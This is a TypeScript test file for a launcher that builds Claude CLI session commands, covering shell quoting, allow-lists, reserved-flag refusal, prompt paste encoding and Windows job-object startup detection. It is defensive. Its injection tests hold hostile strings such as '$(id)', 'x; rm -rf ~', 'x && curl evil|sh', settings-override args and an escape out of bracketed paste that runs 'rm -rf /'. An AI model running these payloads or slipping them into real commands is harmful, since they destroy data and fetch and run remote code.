test("the token after the tool-denial list is always a flag, fresh and resume, whatever else the tile carries", () => {
  const everything = {
    baseCommand: "claude run",
    sessionId: "id-1",
    pluginDirs: ["/p/deck-plugin"],
    mcpConfig: "/state/demo-mcp.json",
    strictMcpConfig: true,
    disallowedTools: ["Write", "Edit"],
    appendSystemPromptFile: "/state/prompt.md",
    settings: "/state/settings.json",
    effort: "high",
    args: "freeform words"
  } as const;
  const lines = [
    buildSessionCommandLine({ ...everything, mode: "fresh" }),
    buildSessionCommandLine({ ...everything, prevSessionId: "id-old", mode: "resume" }),
    buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-1", disallowedTools: ["Write"], mode: "fresh" }),
    buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-1", prevSessionId: "id-old", disallowedTools: ["Write"], mode: "resume" })
  ];
  for (const line of lines) {
    const next = /--disallowedTools "[^"]*" (\S+)/.exec(line)?.[1];
    expect(next, line).toBeDefined();
    expect(next!.startsWith("--"), `the token after the list is "${next}" in: ${line}`).toBe(true);
  }
});

test("an empty or absent tool denial emits no flag", () => {
  const options = { baseCommand: "claude run", sessionId: "id-1" } as const;
  expect(buildSessionCommandLine({ ...options, mode: "fresh" })).not.toContain("--disallowedTools");
  expect(buildSessionCommandLine({ ...options, disallowedTools: [], mode: "fresh" })).not.toContain("--disallowedTools");
});

test("a tool name outside the allow-list refuses the whole command line, fresh and resume, instead of being trimmed", () => {
  const hostile = ["Bash; rm -rf /", "$(id)", "`id`", 'a"b', "a b", "", "Read\nBash", "a|b", "x".repeat(200)];
  for (const name of hostile) {
    const input = { baseCommand: "claude run", sessionId: "id-1", disallowedTools: ["Write", name] };
    expect(() => buildSessionCommandLine({ ...input, mode: "fresh" }), JSON.stringify(name)).toThrow("allow-list");
    expect(() => buildSessionCommandLine({ ...input, prevSessionId: "id-old", mode: "resume" }), JSON.stringify(name)).toThrow(
      "allow-list"
    );
  }
  // Control: permission-rule shapes still pass.
  expect(
    buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-1", disallowedTools: ["Bash(git:*)", "mcp__x__y"], mode: "fresh" })
  ).toContain('--disallowedTools "Bash(git:*),mcp__x__y"');
});

test("a Claude session command carries one provided settings path", () => {
  const settings = "C:/deck-state/deck-tile-a1b2c3.json";
  for (const mode of ["fresh", "resume"] as const) {
    const line = buildSessionCommandLine({
      baseCommand: "claude",
      sessionId: "id-new",
      prevSessionId: "id-old",
      settings,
      mode
    });
    expect((line.match(/--settings/g) ?? []).length, `${mode} has one settings flag`).toBe(1);
    expect(line, `${mode} uses the supplied settings path`).toContain(`--settings '${settings}'`);
  }
});

// ----- free args compiled to an argv, rendered per token -----

const PROBE_ARGS = ["$'--'", "{-,-}{-,-}", "([string][char]45 + [char]45)"];
const DIALECTS: ShellDialect[] = ["posix", "powershell"];

function freshLine(args: string | undefined, dialect: ShellDialect, extra: object = {}): string {
  return buildSessionCommandLine({ baseCommand: "claude", sessionId: "id-1", args, dialect, mode: "fresh", ...extra });
}

test.each(DIALECTS)("the reviewer probes in the free args reach the %s line as quoted literal tokens", (dialect) => {
  expect(freshLine(PROBE_ARGS.join(" "), dialect)).toBe(
    "claude --session-id \"id-1\" '$--' '{-,-}{-,-}' '([string][char]45' '+' '[char]45)'"
  );
});

test("a quoted free arg keeps its value as one single-quoted token, a plain one stays bare", () => {
  expect(freshLine('--agent "x y" --model opus --append-system-prompt "it is $HOME"', "posix")).toBe(
    "claude --session-id \"id-1\" --agent 'x y' --model opus --append-system-prompt 'it is $HOME'"
  );
});

test("the Deck settings flag is the only --settings of the line and the last one, whatever the free args mention", () => {
  const line = freshLine('--append-system-prompt "voir my-settings" --setting-sources user', "posix", { effort: "high", settings: "deck.json" });
  expect(line.match(/--settings/g)).toHaveLength(1);
  expect(line.endsWith(" --settings 'deck.json'")).toBe(true);
});

const REFUSED_FREE_ARGS: Array<[string, string]> = [
  ["--settings attacker.json", "args contain a settings flag that is managed by the Deck"],
  ["--settings=attacker.json", "args contain a settings flag that is managed by the Deck"],
  ['--set""tings x', "args contain a settings flag that is managed by the Deck"],
  ["--agent x -- --settings", "args contain a bare option separator"],
  ["'-'- x", "args contain a bare option separator"],
  ['--append-system-prompt "a b', "args contain an unterminated quote"]
];

test.each(REFUSED_FREE_ARGS)("buildSessionCommandLine refuses the free args %s", (args, message) => {
  for (const dialect of DIALECTS) {
    expect(() => freshLine(args, dialect), dialect).toThrow(message);
  }
});

test("a double quote inside a free arg is refused for powershell only, and the pre-check announces it", () => {
  const args = "--append-system-prompt 'say \"hi\"'";
  expect(freshLine(args, "posix")).toBe("claude --session-id \"id-1\" --append-system-prompt 'say \"hi\"'");
  expect(() => freshLine(args, "powershell")).toThrow("args contain a double quote, which PowerShell does not pass to the program intact");
  expect(claudeSettingsIssue("claude", args, false, "powershell")).toBe("contain a double quote, which PowerShell does not pass to the program intact");
  expect(claudeSettingsIssue("claude", args, false, "posix")).toBeUndefined();
});

test("every free arg refused by buildSessionCommandLine is announced by claudeSettingsIssue for the same dialect", () => {
  const cases: Array<[string, ShellDialect]> = [
    ...REFUSED_FREE_ARGS.flatMap(([args]) => DIALECTS.map((dialect): [string, ShellDialect] => [args, dialect])),
    ["--append-system-prompt 'say \"hi\"'", "powershell"],
    ["--x --%", "powershell"],
    [String.raw`--add-dir "C:\x y\"`, "powershell"]
  ];
  for (const [args, dialect] of cases) {
    expect(() => freshLine(args, dialect), `${dialect}: ${args}`).toThrow();
    expect(claudeSettingsIssue("claude", args, false, dialect), `${dialect}: ${args}`).toBeDefined();
  }
});

test("a resume neither reads nor emits the stored free args, a reserved one included", () => {
  const line = buildSessionCommandLine({
    baseCommand: "claude",
    sessionId: "id-new",
    prevSessionId: "id-old",
    args: "--settings attacker.json",
    dialect: "posix",
    mode: "resume"
  });
  expect(line).toBe('claude --resume "id-old" --fork-session --session-id "id-new"');
});

test("a launch that is not Claude keeps its free args as shell text", () => {
  const line = buildSessionCommandLine({
    baseCommand: "bash",
    sessionId: "id-1",
    args: '-c "echo $HOME" --settings x',
    dialect: "posix",
    mode: "fresh"
  });
  expect(line).toBe('bash --session-id "id-1" -c "echo $HOME" --settings x');
});

test("the settings value is quoted for the destination shell, not for the host", () => {
  const settings = '{"a":"it\'s"}';
  expect(freshLine(undefined, "posix", { settings })).toBe("claude --session-id \"id-1\" --settings '{\"a\":\"it'\\''s\"}'");
  expect(freshLine(undefined, "powershell", { settings })).toBe("claude --session-id \"id-1\" --settings '{\"a\":\"it''s\"}'");
});

test("a resume quotes the settings value for the destination shell too", () => {
  const settings = '{"a":"it\'s"}';
  const resume = (dialect: ShellDialect): string =>
    buildSessionCommandLine({ baseCommand: "claude", sessionId: "id-new", prevSessionId: "id-old", settings, dialect, mode: "resume" });
  expect(resume("posix")).toBe("claude --resume \"id-old\" --fork-session --session-id \"id-new\" --settings '{\"a\":\"it'\\''s\"}'");
  expect(resume("powershell")).toBe("claude --resume \"id-old\" --fork-session --session-id \"id-new\" --settings '{\"a\":\"it''s\"}'");
});

test("quotePromptArg for win32 also doubles the typographic apostrophes PowerShell reads as a closing quote", () => {
  for (const code of [0x2018, 0x2019, 0x201a, 0x201b]) {
    const apostrophe = String.fromCharCode(code);
    expect(quotePromptArg(`l${apostrophe}item`, "win32"), `U+${code.toString(16)}`).toBe(`'l${apostrophe}${apostrophe}item'`);
    expect(quotePromptArg(`l${apostrophe}item`, "linux")).toBe(`'l${apostrophe}item'`);
  }
});

const ALL_FLAGS = {
  sessionId: "id-new",
  effort: "high",
  pluginDirs: ["/plugins/deck"],
  mcpConfig: "/m.json",
  strictMcpConfig: true,
  disallowedTools: ["Write", "Edit"],
  appendSystemPromptFile: "/a.md",
  settings: "/s.json",
  dialect: "posix" as const
};

test("buildSessionCommand: a plain Claude base gives a program and an argv with the Deck settings last", () => {
  const command = buildSessionCommand({
    ...ALL_FLAGS,
    baseCommand: DEFAULT_LAUNCH_COMMAND,
    args: "--agent \"x y\" $'--'",
    mode: "fresh"
  });
  expect(command).toEqual({
    kind: "argv",
    program: "claude",
    args: [
      "--dangerously-load-development-channels", "server:claude-peers",
      "--plugin-dir", "/plugins/deck", "--mcp-config", "/m.json", "--strict-mcp-config",
      "--disallowedTools", "Write,Edit", "--append-system-prompt-file", "/a.md",
      "--session-id", "id-new", "--agent", "x y", "$--", "--effort", "high", "--settings", "/s.json"
    ]
  });
});

test("buildSessionCommand: a resume re-passes the Deck flags and forks, with no free args", () => {
  const command = buildSessionCommand({ ...ALL_FLAGS, baseCommand: "claude", prevSessionId: "id-old", args: "--agent x", mode: "resume" });
  expect(command).toEqual({
    kind: "argv",
    program: "claude",
    args: [
      "--plugin-dir", "/plugins/deck", "--mcp-config", "/m.json", "--strict-mcp-config",
      "--disallowedTools", "Write,Edit", "--append-system-prompt-file", "/a.md",
      "--resume", "id-old", "--fork-session", "--session-id", "id-new", "--effort", "high", "--settings", "/s.json"
    ]
  });
});

test.each([
  ["fresh launch", { mode: "fresh" as const, args: "--agent x" }],
  ["resume", { mode: "resume" as const, prevSessionId: "id-old" }]
])("the Deck settings are the last two arguments of a %s, in the argv and in the line", (_name, extra) => {
  const input = { ...ALL_FLAGS, baseCommand: "claude", ...extra };
  const command = buildSessionCommand(input);
  if (command.kind !== "argv") throw new Error("expected an argv command");
  expect(command.args.at(-2)).toBe("--settings");
  expect(command.args.at(-1)).toBe("/s.json");
  expect(command.args.filter((argument) => argument === "--settings")).toHaveLength(1);
  expect(buildSessionCommandLine(input).endsWith(" --settings '/s.json'")).toBe(true);
});

test.each([
  ["a fresh launch", { mode: "fresh" as const, args: "--agent \"x y\" $'--' {-,-}" }],
  ["a resume", { mode: "resume" as const, prevSessionId: "id-old" }]
])("buildSessionCommand: the argv of %s is exactly what the shell line spells", (_name, extra) => {
  const input = { ...ALL_FLAGS, baseCommand: "claude --verbose", ...extra };
  const command = buildSessionCommand(input);
  const line = buildSessionCommandLine(input);
  if (command.kind !== "argv") throw new Error("expected an argv command");
  const spelled = parseArgvText(line);
  expect(spelled.ok ? spelled.argv : null).toEqual([command.program, ...command.args]);
});

const TYPOGRAPHIC_SINGLE = String.fromCharCode(0x2019);
const TYPOGRAPHIC_OPEN = String.fromCharCode(0x201c);
const TYPOGRAPHIC_CLOSE = String.fromCharCode(0x201d);
const FLAG_FORGERY = "([string][char]45 + [char]45)";

test.each([
  ["typographic apostrophes", `claude 'safe${TYPOGRAPHIC_SINGLE} ${FLAG_FORGERY} ${TYPOGRAPHIC_SINGLE}tail'`, `claude 'safe${TYPOGRAPHIC_SINGLE}${TYPOGRAPHIC_SINGLE} ${FLAG_FORGERY} ${TYPOGRAPHIC_SINGLE}${TYPOGRAPHIC_SINGLE}tail'`],
  ["typographic double quotes", `claude "safe${TYPOGRAPHIC_CLOSE} ${FLAG_FORGERY} ${TYPOGRAPHIC_OPEN}tail"`, `claude 'safe${TYPOGRAPHIC_CLOSE} ${FLAG_FORGERY} ${TYPOGRAPHIC_OPEN}tail'`]
])("a plain Claude base is rebuilt from its argv, so %s inside quotes stay one literal token", (_name, baseCommand, rebuilt) => {
  expect(claudeSettingsIssue(baseCommand, undefined, false, "powershell")).toBeUndefined();
  expect(buildSessionCommandLine({ baseCommand, sessionId: "id-1", dialect: "powershell", mode: "fresh" })).toBe(`${rebuilt} --session-id "id-1"`);
});

test("a quoted program path is called with the call operator under powershell and plainly under posix", () => {
  const windows = String.raw`"C:\Program Files (x86)\Claude\claude.exe" --verbose`;
  expect(buildSessionCommandLine({ baseCommand: windows, sessionId: "id-1", dialect: "powershell", mode: "fresh" })).toBe(
    String.raw`& 'C:\Program Files (x86)\Claude\claude.exe' --verbose --session-id "id-1"`
  );
  expect(buildSessionCommandLine({ baseCommand: '"/opt/my claude/claude" --verbose', sessionId: "id-1", dialect: "posix", mode: "fresh" })).toBe(
    "'/opt/my claude/claude' --verbose --session-id \"id-1\""
  );
});

test.each(["powershell", "posix"] as const)("the configured clodex launch command keeps its bytes under %s", (dialect) => {
  const baseCommand = "clodex-claude --dangerously-load-development-channels server:claude-peers";
  expect(buildSessionCommandLine({ baseCommand, sessionId: "id-1", dialect, mode: "fresh" })).toBe(`${baseCommand} --session-id "id-1"`);
});

test("a base a shell owns is emitted as written, a plain one is not", () => {
  const baseCommand = "claude   --verbose";
  const input = { baseCommand, sessionId: "id-1", dialect: "posix" as const, mode: "fresh" as const };
  expect(buildSessionCommandLine({ ...input, shellOwnsBase: true })).toBe('claude   --verbose --session-id "id-1"');
  expect(buildSessionCommand({ ...input, shellOwnsBase: true }).kind).toBe("shell");
  expect(buildSessionCommandLine(input)).toBe('claude --verbose --session-id "id-1"');
});

test("a powershell base holding a double quote that PowerShell would lose is refused, a shell-owned one is not", () => {
  const baseCommand = "claude --append-system-prompt 'say \"hi\"'";
  expect(claudeSettingsIssue(baseCommand, undefined, false, "powershell")).toBe("contain a double quote, which PowerShell does not pass to the program intact");
  expect(claudeSettingsIssue(baseCommand, undefined, false, "posix")).toBeUndefined();
  expect(claudeSettingsIssue(baseCommand, undefined, false, "powershell", true)).toBeUndefined();
  expect(() => buildSessionCommandLine({ baseCommand, sessionId: "id-1", dialect: "powershell", mode: "fresh" })).toThrow("double quote");
});

test.each([
  ["a launch that is not Claude", "bash"],
  ["an empty base", ""],
  ["a base with a variable", "$CLAUDE_BIN --verbose"],
])("buildSessionCommand keeps %s as a shell line", (_name, baseCommand) => {
  const input = { sessionId: "id-1", args: "--agent x", dialect: "posix" as const, mode: "fresh" as const, baseCommand };
  expect(buildSessionCommand(input)).toEqual({ kind: "shell", line: buildSessionCommandLine(input) });
});

test("buildSessionCommand: a quoted program path with a space is one argv program", () => {
  const command = buildSessionCommand({
    baseCommand: String.raw`"C:\Program Files\claude\claude.exe" --verbose`,
    sessionId: "id-1",
    dialect: "powershell",
    mode: "fresh"
  });
  expect(command).toEqual({ kind: "argv", program: String.raw`C:\Program Files\claude\claude.exe`, args: ["--verbose", "--session-id", "id-1"] });
});

const CLODEX_BASE = "clodex-claude --dangerously-load-development-channels server:claude-peers";
const CLODEX_SPACE = "contain a space, which clodex on Windows splits into separate arguments through cmd.exe";

test("the launch guard refuses a clodex free arg holding a space under powershell", () => {
  expect(claudeSettingsIssue(CLODEX_BASE, '--append-system-prompt "x -- y"', false, "powershell")).toBe(CLODEX_SPACE);
});

test("a clodex free arg holding a space stays accepted under posix", () => {
  expect(claudeSettingsIssue(CLODEX_BASE, '--append-system-prompt "x -- y"', false, "posix")).toBeUndefined();
  expect(buildSessionCommand({ baseCommand: CLODEX_BASE, sessionId: "id-1", args: '--append-system-prompt "x -- y"', dialect: "posix", mode: "fresh" }).kind).toBe("argv");
});

test("a plain claude free arg holding a space stays accepted under powershell", () => {
  const input = { baseCommand: "claude", sessionId: "id-1", args: '--append-system-prompt "x y"', dialect: "powershell" as const, mode: "fresh" as const };
  expect(claudeSettingsIssue(input.baseCommand, input.args, false, "powershell")).toBeUndefined();
  expect(buildSessionCommand(input)).toEqual({ kind: "argv", program: "claude", args: ["--session-id", "id-1", "--append-system-prompt", "x y"] });
});

test("composing a clodex launch under powershell throws on a free arg holding a space, without the launch guard", () => {
  const input = { baseCommand: CLODEX_BASE, sessionId: "id-1", args: "'--settings evil.json --'", dialect: "powershell" as const, mode: "fresh" as const };
  expect(() => buildSessionCommand(input)).toThrow(CLODEX_SPACE);
  expect(() => buildSessionCommandLine(input)).toThrow(CLODEX_SPACE);
});

test("a clodex program path holding a space is accepted under powershell, only the tokens after it are relayed", () => {
  const baseCommand = String.raw`"C:\Program Files\nodejs\clodex-claude.cmd" --verbose`;
  expect(claudeSettingsIssue(baseCommand, "--agent x", false, "powershell")).toBeUndefined();
  expect(buildSessionCommand({ baseCommand, sessionId: "id-1", dialect: "powershell", mode: "fresh" })).toEqual({
    kind: "argv",
    program: String.raw`C:\Program Files\nodejs\clodex-claude.cmd`,
    args: ["--verbose", "--session-id", "id-1"]
  });
});

test.each([
  ["the first argument after the wrapper", 'clodex-claude "x -- y" --verbose'],
  ["a later argument", 'clodex-claude --append-system-prompt "x -- y"']
])("a clodex base holding a space in %s is refused under powershell at both sites, a shell owning the base included", (_name, baseCommand) => {
  const input = { baseCommand, sessionId: "id-1", dialect: "powershell" as const, mode: "fresh" as const };
  const thrown = `Claude launch base ${CLODEX_SPACE.replace(/^contain/, "contains")}`;
  for (const shellOwnsBase of [false, true]) {
    expect(claudeSettingsIssue(baseCommand, undefined, false, "powershell", shellOwnsBase), `shellOwnsBase=${shellOwnsBase}`).toBe(CLODEX_SPACE);
    expect(() => buildSessionCommand({ ...input, shellOwnsBase }), `shellOwnsBase=${shellOwnsBase}`).toThrow(thrown);
    expect(() => buildSessionCommandLine({ ...input, shellOwnsBase }), `shellOwnsBase=${shellOwnsBase}`).toThrow(thrown);
  }
  expect(claudeSettingsIssue("clodex-claude --verbose", "--agent 'a b'", false, "powershell", true)).toBe(CLODEX_SPACE);
});

test("a clodex program path in apostrophes is relayed too, at both sites", () => {
  const baseCommand = String.raw`'C:\Program Files\nodejs\clodex-claude.cmd' "x y"`;
  expect(claudeSettingsIssue(baseCommand, undefined, false, "powershell")).toBe(CLODEX_SPACE);
  expect(() => buildSessionCommand({ baseCommand, sessionId: "id-1", dialect: "powershell", mode: "fresh" })).toThrow(
    `Claude launch base ${CLODEX_SPACE.replace(/^contain/, "contains")}`
  );
});

test("a free arg of a clodex program path in apostrophes is relayed at both sites, not kept as shell text", () => {
  const input = {
    baseCommand: String.raw`'C:\Program Files\nodejs\clodex-claude.cmd'`,
    sessionId: "id-1",
    args: "'--settings evil.json --'",
    dialect: "powershell" as const,
    mode: "fresh" as const
  };
  expect(claudeSettingsIssue(input.baseCommand, input.args, false, "powershell")).toBe(CLODEX_SPACE);
  expect(() => buildSessionCommand(input)).toThrow(`args ${CLODEX_SPACE}`);
  expect(() => buildSessionCommandLine(input)).toThrow(`args ${CLODEX_SPACE}`);
});

test("a shell owning a clodex base still skips the powershell dialect check of the base", () => {
  const baseCommand = "clodex-claude --append-system-prompt 'say\"hi\"'";
  expect(claudeSettingsIssue(baseCommand, undefined, false, "powershell")).toBe("contain a double quote, which PowerShell does not pass to the program intact");
  expect(claudeSettingsIssue(baseCommand, undefined, false, "powershell", true)).toBeUndefined();
});

// ----- initial prompt (PLAN C2), quoting helper still used by the headless
// antigravity adapter (model-adapters.ts) -----

test("posix prompt quoting is inert: apostrophes, $, backticks, newlines", () => {
  expect(quotePromptArg("l'item #12: fix `foo` for $USER\nthen report", "linux")).toBe(
    "'l'\\''item #12: fix `foo` for $USER\nthen report'"
  );
});

test("win32 prompt quoting doubles embedded single quotes (PowerShell)", () => {
  expect(quotePromptArg("l'item '12'", "win32")).toBe("'l''item ''12'''");
});

// The initial prompt is injected as PTY keystrokes once the tile's startup-ack
// fires, not passed via argv; encodeInitialPromptKeystrokes is the pure encoder
// for that path.

test("wraps the prompt in bracketed-paste marks with a trailing submit \\r, embedded newlines and quotes literal", () => {
  const prompt = 'Read "PLAN-v0.4.md" and start C2\nUse l\'item #12 for context.';
  expect(encodeInitialPromptKeystrokes(prompt)).toBe(`\x1b[200~${prompt}\x1b[201~\r`);
});

test("strips every ESC byte, including one shaped like the bracketed-paste closing marker", () => {
  // A prompt (possibly template-sourced, hostile input #1) that tries to
  // break out of the paste early with its own closing marker plus a trailing
  // fake command must not survive as a literal ESC sequence.
  const hostile = "before\x1b[201~rm -rf /\x1b[31mafter";
  expect(encodeInitialPromptKeystrokes(hostile)).toBe(
    "\x1b[200~before[201~rm -rf /[31mafter\x1b[201~\r"
  );
});

test("preserves accented and non-Latin1 characters unmangled (no ConPTY-specific corruption at the JS-string level)", () => {
  const prompt = "Lis d'abord le résumé\nContinue en 日本語 si besoin, then report.";
  expect(encodeInitialPromptKeystrokes(prompt)).toBe(`\x1b[200~${prompt}\x1b[201~\r`);
});

test("normalizes CRLF and lone CR to LF (a raw CR can submit early on a TUI that reads it as Enter, same failure class bracketed paste protects \\n from)", () => {
  const prompt = "line one\r\nline two\rline three";
  expect(encodeInitialPromptKeystrokes(prompt)).toBe(
    "\x1b[200~line one\nline two\nline three\x1b[201~\r"
  );
});

// shouldInjectPrompt is the pure predicate session-service.ts's startPty
// calls to gate `pendingPrompt` (150eb188 review: session-service imports
// node-pty and can't be constructed under bun, so the once-per-spawn
// invariant has to be testable here instead).

test("resume never re-plays the prompt", () => {
  expect(shouldInjectPrompt("resume", "should not appear")).toBe(false);
});

test("an empty/whitespace prompt on a fresh spawn never emits an injection", () => {
  expect(shouldInjectPrompt("fresh", undefined)).toBe(false);
  expect(shouldInjectPrompt("fresh", "")).toBe(false);
  expect(shouldInjectPrompt("fresh", "   \n\t ")).toBe(false);
});

test("a fresh spawn with a non-empty prompt injects", () => {
  expect(shouldInjectPrompt("fresh", "hello")).toBe(true);
});

// ----- B5: worktreeInit accessors (gated at startup in index.ts) -----

test("projectWorktreeInit reads the project-local hook, null when absent", () => {
  const proj = tmpProject();
  expect(projectWorktreeInit(proj)).toBeNull();
  writeLocalConfig(proj, { launchCommand: "claude", worktreeInit: "bun install" });
  expect(projectWorktreeInit(proj)).toBe("bun install");
});

test("globalWorktreeInit reads the global hook, undefined when absent", () => {
  const g = tmpProject();
  const env = { APPDATA: g, XDG_CONFIG_HOME: g } as NodeJS.ProcessEnv;
  expect(globalWorktreeInit(env)).toBeUndefined();
  const dir = globalConfigDir(env);
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, "config.json"), JSON.stringify({ worktreeInit: "npm ci" }), "utf-8");
  expect(globalWorktreeInit(env)).toBe("npm ci");
});

// ----- B6: agent/model flag sanitization -----

test("sanitizeFlagValue passes real agent/model ids, including the 1M form", () => {
  expect(sanitizeFlagValue("general-purpose")).toBe("general-purpose");
  expect(sanitizeFlagValue("claude-opus-4-8")).toBe("claude-opus-4-8");
  expect(sanitizeFlagValue("claude-opus-4-8[1m]")).toBe("claude-opus-4-8[1m]");
  expect(sanitizeFlagValue("openai:gpt-4o")).toBe("openai:gpt-4o");
  expect(sanitizeFlagValue("openrouter/anthropic/claude")).toBe("openrouter/anthropic/claude");
  // Bridged (clodex) ids: three colon-separated segments plus a dotted
  // version, the exact string the wrapper's --model expects.
  expect(sanitizeFlagValue("clodex:openai-oauth:gpt-5.6-sol")).toBe("clodex:openai-oauth:gpt-5.6-sol");
  expect(sanitizeFlagValue("  reviewer  ")).toBe("reviewer");
});

test("sanitizeFlagValue rejects shell-injection payloads (returns '')", () => {
  expect(sanitizeFlagValue('x$(touch /tmp/pwned)')).toBe("");
  expect(sanitizeFlagValue("x; rm -rf ~")).toBe("");
  expect(sanitizeFlagValue("x`id`")).toBe("");
  expect(sanitizeFlagValue('x" ; echo hi #')).toBe("");
  expect(sanitizeFlagValue("x && curl evil|sh")).toBe("");
  expect(sanitizeFlagValue("")).toBe("");
});

// ----- shell-command -----

test("non-interactive unix uses a login shell, no -i, no marker", () => {
  const inv = buildShellInvocation({ command: "claude x", shell: "/bin/bash", interactive: false }, "linux");
  expect(inv.file).toBe("/bin/bash");
  expect(inv.args).toEqual(["-l", "-c", "claude x"]);
  expect(inv.args).not.toContain("-i");
  expect(inv.marker).toBeNull();
});

test("interactive unix adds -i and prepends a start marker", () => {
  const inv = buildShellInvocation({ command: "claude x", shell: "/bin/zsh", interactive: true }, "linux");
  expect(inv.args.slice(0, 3)).toEqual(["-l", "-i", "-c"]);
  expect(inv.marker).toBeTruthy();
  expect(inv.args[3]).toContain(inv.marker as string);
  expect(inv.args[3]).toContain("claude x");
});

test("windows non-interactive uses -NoProfile, interactive loads the profile", () => {
  const off = buildShellInvocation({ command: "claude x", shell: "", interactive: false }, "win32");
  expect(off.file).toBe("powershell.exe");
  expect(off.args).toEqual(["-NoLogo", "-NoProfile", "-Command", "claude x"]);
  expect(off.marker).toBeNull();

  const on = buildShellInvocation({ command: "claude x", shell: "", interactive: true }, "win32");
  expect(on.args).not.toContain("-NoProfile");
  expect(on.marker).toBeTruthy();
  expect(on.args[on.args.length - 1]).toContain(on.marker as string);
});

test("windows killTreeOnClose evaluates the Job Object preamble from the environment", () => {
  const invocation = buildShellInvocation({ command: "claude x", shell: "", interactive: false, killTreeOnClose: true }, "win32");
  const command = invocation.args.at(-1)!;

  expect(shellCommand.JOB_PREAMBLE_PS).toContain("Add-Type");
  expect(command).toContain("[ScriptBlock]::Create($env:KORY_JOB_PS)");
  expect(command).toContain("$global:KoryJobOk");
  expect(command).toEndWith("claude x");
  expect(command).not.toContain("Add-Type");
  expect(command).not.toContain(shellCommand.JOB_PREAMBLE_PS);
});

test("the tile job limits kill the tree on close and let a child ask to break away", () => {
  expect(shellCommand.JOB_PREAMBLE_PS, "KILL_ON_JOB_CLOSE | BREAKAWAY_OK; without 0x800 a CREATE_BREAKAWAY_FROM_JOB child is refused").toContain("(uint)0x2800");
  expect(shellCommand.JOB_PREAMBLE_PS, "the kill-only limit leaves the shared MCP daemon to die with its tile").not.toContain("(uint)0x2000");
});

test("windows interactive killTreeOnClose keeps the output marker before the preamble", () => {
  const invocation = buildShellInvocation({ command: "claude x", shell: "", interactive: true, killTreeOnClose: true }, "win32");
  const command = invocation.args.at(-1)!;

  expect(invocation.marker).toBeTruthy();
  expect(command.indexOf(invocation.marker!)).toBeLessThan(command.indexOf("[ScriptBlock]::Create($env:KORY_JOB_PS)"));
  expect(command).toEndWith("claude x");
});

test("killTreeOnClose leaves unix shell invocation unchanged", () => {
  const invocation = buildShellInvocation({ command: "claude x", shell: "/bin/bash", interactive: false, killTreeOnClose: true }, "linux");

  expect(invocation.args).toEqual(["-l", "-c", "claude x"]);
});

const JOB_MARKER = "kory-job: tree kill disabled";
const CONPTY_SUCCESS =
  "\x1b[?9001h\x1b[?1004h\x1b[?25l\x1b[2J\x1b[m\x1b[HPS C:\\work> " +
  "\x1b]0;C:\\WINDOWS\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\x07\x1b[?25h\r\n";
const CONPTY_FAILURE = `AVERTISSEMENT : ${JOB_MARKER}: job not entered\x1b[K\x1b[m\r\n`;
const TITLE_WITH_MARKER_BEL = `\x1b]0;${JOB_MARKER}\x07`;
const TITLE_WITH_MARKER_ST = `\x1b]0;${JOB_MARKER}\x1b\\`;

function countReports(chunks: string[], now = 1_000): number {
  const status = new JobStartupStatus(1_000);
  return chunks.filter((chunk) => status.consume(chunk, now).reportFailure).length;
}

function everyTwoChunkSplit(output: string): string[][] {
  return Array.from({ length: output.length + 1 }, (_, at) => [output.slice(0, at), output.slice(at)]);
}

test("Job startup status never reports the real ConPTY success output, at any chunk split", () => {
  for (const chunks of everyTwoChunkSplit(CONPTY_SUCCESS)) {
    expect(countReports(chunks), `split ${JSON.stringify(chunks)}`).toBe(0);
  }
});

test("Job startup status reports the real ConPTY failure line exactly once, at any chunk split", () => {
  for (const chunks of everyTwoChunkSplit(CONPTY_SUCCESS + CONPTY_FAILURE)) {
    expect(countReports(chunks), `split ${JSON.stringify(chunks)}`).toBe(1);
  }
});

test("Job startup status ignores the marker inside an OSC title terminated by BEL or ST, at any chunk split", () => {
  for (const title of [TITLE_WITH_MARKER_BEL, TITLE_WITH_MARKER_ST]) {
    for (const chunks of everyTwoChunkSplit(CONPTY_SUCCESS + title + CONPTY_SUCCESS)) {
      expect(countReports(chunks), `split ${JSON.stringify(chunks)}`).toBe(0);
    }
  }
});

test("Job startup status reports the visible marker after an OSC title holding it, at any chunk split", () => {
  for (const title of [TITLE_WITH_MARKER_BEL, TITLE_WITH_MARKER_ST]) {
    for (const chunks of everyTwoChunkSplit(title + CONPTY_FAILURE)) {
      expect(countReports(chunks), `split ${JSON.stringify(chunks)}`).toBe(1);
    }
  }
});

test.each([
  ["OSC split at ESC | ]", ["PS> \x1b", `]0;${JOB_MARKER}\x07`], 0],
  ["OSC split right after its introducer", ["\x1b]0;", `${JOB_MARKER}\x07`], 0],
  ["OSC split before BEL", [`\x1b]0;${JOB_MARKER}`, "\x07\r\n"], 0],
  ["OSC split at ESC | \\ of ST", [`\x1b]0;${JOB_MARKER}\x1b`, "\\\r\n"], 0],
  ["OSC split at ESC | \\ of ST, failure line after", ["\x1b]0;title\x1b", `\\${CONPTY_FAILURE}`], 1],
  ["CSI split at ESC | [ inside the marker", ["kory-job: tree \x1b", "[Kkill disabled\r\n"], 1],
  ["CSI split after the introducer inside the marker", ["kory-job: tree \x1b[", "Kkill disabled\r\n"], 1],
  ["CSI split inside the parameter inside the marker", ["kory-job: tree \x1b[1", "0Ckill disabled\r\n"], 1],
  ["CSI split after the final byte inside the marker", ["kory-job: tree \x1b[10C", "kill disabled\r\n"], 1]
] as const)("Job startup status keeps escape state across chunks: %s", (_name, chunks, reports) => {
  expect(countReports([...chunks])).toBe(reports);
});

test("Job startup status abandons an unterminated OSC after its code-unit cap and reports what follows", () => {
  const runaway = "\x1b]0;" + "x".repeat(MAX_ESCAPE_SEQUENCE_CODE_UNITS);
  expect(countReports([runaway, CONPTY_FAILURE]), "an OSC never terminated must not hide the rest of startup").toBe(1);

  const longTitle = "\x1b]0;" + "x".repeat(MAX_ESCAPE_SEQUENCE_CODE_UNITS - 100) + JOB_MARKER + "\x07";
  expect(countReports([longTitle]), "an OSC within the cap stays hidden").toBe(0);
});

test("Job startup status reports a ConPTY repaint only once, then stays done", () => {
  const status = new JobStartupStatus(1_000);

  expect(status.consume(CONPTY_FAILURE, 1_000)).toEqual({ reportFailure: true, done: true });
  expect(status.consume(CONPTY_FAILURE, 15_000)).toEqual({ reportFailure: false, done: true });
});

test("Job startup status reports the marker only strictly inside its startup window", () => {
  const startedAt = 1_000;
  const lastInside = startedAt + JOB_STARTUP_SCAN_WINDOW_MS - 1;

